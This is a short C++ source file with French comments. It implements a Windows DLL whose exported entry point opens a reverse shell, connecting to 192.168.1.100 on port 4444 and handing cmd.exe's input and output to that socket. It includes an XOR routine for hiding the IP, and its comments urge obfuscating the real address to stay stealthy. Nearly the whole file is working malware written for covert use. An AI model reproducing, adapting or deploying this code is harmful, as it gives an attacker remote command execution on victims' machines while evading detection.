#include <winsock2.h>
#include <windows.h>
#include <string>

#pragma comment(lib, "ws2_32.lib")

// Fonction simple pour masquer l'IP (Clé : 'H')
std::string obfuscate(std::string data) {
    std::string output = data;
    for (int i = 0; i < data.size(); i++)
        output[i] = data[i] ^ 'H';
    return output;
}

void StartReverseShell(std::string ip, int port) {
    WSADATA wsaData;
    SOCKET s1;
    struct sockaddr_in addr;
    STARTUPINFO sinfo;
    PROCESS_INFORMATION pinfo;

    WSAStartup(MAKEWORD(2,2), &wsaData);
    s1 = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, (unsigned int)NULL, (unsigned int)NULL);

    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    addr.sin_addr.s_addr = inet_addr(ip.c_str());

    if (WSAConnect(s1, (SOCKADDR*)&addr, sizeof(addr), NULL, NULL, NULL, NULL) != SOCKET_ERROR) {
        memset(&sinfo, 0, sizeof(sinfo));
        sinfo.cb = sizeof(sinfo);
        sinfo.dwFlags = (STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW);
        sinfo.hStdInput = sinfo.hStdOutput = sinfo.hStdError = (HANDLE)s1;
        
        // On lance CMD en mode caché
        CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &sinfo, &pinfo);
    }
}

extern "C" __declspec(dllexport) void CALLBACK IdllEntry(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    // Ton IP "192.168.1.100" XOR 'H' donne cette chaîne bizarre :
    // (A calculer selon ton IP réelle pour être vraiment furtif)
    // Ici on garde l'IP en clair pour ton test, mais le concept est là :
    std::string secretIP = "192.168.1.100"; 
    StartReverseShell(secretIP, 4444);
}
